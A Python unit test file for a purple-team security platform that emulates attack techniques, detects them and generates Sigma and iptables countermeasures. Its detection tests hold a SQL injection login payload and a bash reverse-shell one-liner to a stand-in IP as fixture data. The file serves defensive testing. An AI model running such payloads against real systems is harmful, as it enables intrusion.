"""Unit Test Suite for CHIMERA Purple Team Platform.

Author: Mr. Girish Ramesh Kukreja
"""

import unittest
from chimera.core.red_emulator import RedAdversaryEmulator
from chimera.core.blue_sentinel import BlueSentinelEngine
from chimera.core.white_remediator import WhiteRemediatorEngine
from chimera.core.purple_orchestrator import PurpleTeamOrchestrator


class TestChimeraPlatform(unittest.TestCase):

    def setUp(self):
        self.red = RedAdversaryEmulator(simulation_id="TEST-SIM-001")
        self.blue = BlueSentinelEngine()
        self.white = WhiteRemediatorEngine()
        self.orchestrator = PurpleTeamOrchestrator()

    def test_red_single_technique_execution(self):
        event = self.red.execute_technique("T1190")
        self.assertEqual(event["technique_id"], "T1190")
        self.assertEqual(event["tactic_phase"], "Initial Access")
        self.assertEqual(event["status"], "EMULATED_SUCCESS")
        self.assertIn("indicators", event)

    def test_red_invalid_technique_raises_error(self):
        with self.assertRaises(ValueError):
            self.red.execute_technique("T9999_INVALID")

    def test_red_full_killchain(self):
        events = self.red.run_full_killchain()
        self.assertEqual(len(events), 6)
        technique_ids = [e["technique_id"] for e in events]
        self.assertIn("T1190", technique_ids)
        self.assertIn("T1552.005", technique_ids)
        self.assertIn("T1496", technique_ids)

    def test_red_ioc_extraction(self):
        event = self.red.execute_technique("T1059.004")
        self.assertIn("198.51.100.23", event["indicators"]["ip_addresses"])

    def test_blue_sqli_detection(self):
        event = {
            "event_id": "EVT-TEST-SQLI",
            "technique_id": "T1190",
            "technique_name": "Exploit Public-Facing Application",
            "raw_payload": "POST /api/login - body: username=admin' OR 1=1--",
            "target": "https://api.internal:8443"
        }
        alerts = self.blue.evaluate_event(event)
        self.assertGreaterEqual(len(alerts), 1)
        self.assertEqual(alerts[0]["severity"], "CRITICAL")
        self.assertGreaterEqual(alerts[0]["confidence_score"], 0.90)

    def test_blue_reverse_shell_detection(self):
        event = {
            "event_id": "EVT-TEST-REVSH",
            "technique_id": "T1059.004",
            "technique_name": "Unix Shell Execution",
            "raw_payload": "bash -i >& /dev/tcp/198.51.100.23/4444 0>&1",
            "target": "srv-prod-01"
        }
        alerts = self.blue.evaluate_event(event)
        self.assertGreaterEqual(len(alerts), 1)
        self.assertEqual(alerts[0]["rule_id"], "SIG-REVSH-002")

    def test_blue_batch_evaluation_metrics(self):
        events = self.red.run_full_killchain()
        summary = self.blue.evaluate_batch(events)
        self.assertEqual(summary["total_events_ingested"], 6)
        self.assertGreaterEqual(summary["detection_coverage_pct"], 80.0)
        self.assertGreaterEqual(summary["mean_time_to_detect_ms"], 0.0)

    def test_white_sigma_rule_generation(self):
        indicators = {"ip_addresses": ["198.51.100.23"], "file_paths": ["/tmp/.x11-unix/kworker"]}
        sigma = self.white.generate_sigma_rule("T1059.004", "Unix Shell Execution", indicators)
        self.assertIn("title: Automated CHIMERA Defense - Unix Shell Execution", sigma)
        self.assertIn("198.51.100.23", sigma)
        self.assertIn("author: Mr. Girish Ramesh Kukreja", sigma)

    def test_white_iptables_containment_generation(self):
        indicators = {"ip_addresses": ["198.51.100.23", "185.193.125.10"]}
        iptables_commands = self.white.generate_iptables_containment(indicators)
        self.assertEqual(len(iptables_commands), 4)
        self.assertTrue(any("198.51.100.23" in cmd for cmd in iptables_commands))

    def test_white_imds_iptables_containment(self):
        indicators = {"ip_addresses": ["169.254.169.254"]}
        cmds = self.white.generate_iptables_containment(indicators)
        self.assertTrue(any("169.254.169.254" in c for c in cmds))
        self.assertTrue(any("CHIMERA-BLOCK-IMDSV1" in c for c in cmds))

    def test_white_remediate_alert(self):
        event = self.red.execute_technique("T1552.005")
        alerts = self.blue.evaluate_event(event)
        self.assertTrue(len(alerts) > 0)
        rem = self.white.remediate_alert(alerts[0], event)
        self.assertEqual(rem["status"], "READY_FOR_DEPLOYMENT")
        self.assertIn("terraform", rem["iac_hardening_patch"])

    def test_purple_campaign_orchestration_and_scorecard(self):
        campaign = self.orchestrator.run_campaign()
        self.assertEqual(campaign["adversary_events_emulated"], 6)
        self.assertGreaterEqual(campaign["threats_detected"], 5)
        self.assertGreaterEqual(campaign["countermeasures_generated"], 5)
        scorecard = campaign["resilience_scorecard"]
        self.assertGreaterEqual(scorecard["overall_resilience_score"], 80.0)
        self.assertIn("A+", scorecard["grade"])
        self.assertIn("IDENTIFY", scorecard["nist_csf_v2_benchmarks"])
        self.assertIn("PROTECT", scorecard["nist_csf_v2_benchmarks"])
        self.assertIn("DETECT", scorecard["nist_csf_v2_benchmarks"])


if __name__ == "__main__":
    unittest.main()
